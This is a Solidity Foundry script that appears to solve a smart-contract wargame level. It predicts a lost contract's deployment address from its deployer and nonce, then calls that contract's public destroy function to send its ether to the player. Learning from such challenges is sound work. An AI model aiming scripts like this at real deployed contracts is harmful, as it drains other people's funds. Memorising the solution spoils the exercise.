// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

// TODO: Define the target contract interface
interface ITarget {
    function destroy(address payable _to) external;
}

contract Attacker {
    function getAddress(
        address deployer,
        uint256 nonce
    ) public pure returns (address) {
        //   Formula:
        //     address = last 20 bytes of keccak256( RLP( [deployer, nonce] ) )

        // This function manually constructs the RLP encoding for the specific case:
        // - deployer is always a 20-byte address
        // - nonce is always a small integer (like 1, 2, 3...)

        // For these cases, the RLP encoding is fixed and simple:
        //     RLP([address, nonce]) =
        //         0xd6       — list prefix, payload length = 22 bytes
        //         0x94       — "string of length 20" (address)
        //         <20 bytes> — deployer
        //         0x??       — nonce in a single byte
        bytes memory data = abi.encodePacked(
            bytes1(0xd6),           // RLP list prefix: 0xc0 + payload_length
                                    // payload = 1 byte (0x94) + 20 bytes (address) + 1 byte (nonce)
                                    // payload_length = 22 (0x16), so prefix = 0xc0 + 0x16 = 0xd6

            bytes1(0x94),   // RLP prefix meaning "next item is a 20-byte string"
                             // 0x80 + 20 = 0x94
            deployer,
            bytes1(uint8(nonce)) // nonce = 1 here
        );

        // keccak256 of the RLP-encoded (deployer, nonce)
        bytes32 hash = keccak256(data);

        // CREATE address is the last 20 bytes of this hash
        return address(uint160(uint256(hash)));
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        Attacker attacker = new Attacker();
        address sdAddress = attacker.getAddress(address(INSTANCE), 1);
        console2.log("SelfDestructable will be at:", sdAddress);
        console2.log("Balance of SelfDestructable:", sdAddress.balance);

        ITarget target = ITarget(sdAddress);
        target.destroy(payable(PLAYER));
        
        console2.log("After selfdestruct:");
        console2.log("Balance of SelfDestructable:", sdAddress.balance);
        tearDownBase();
    }
}
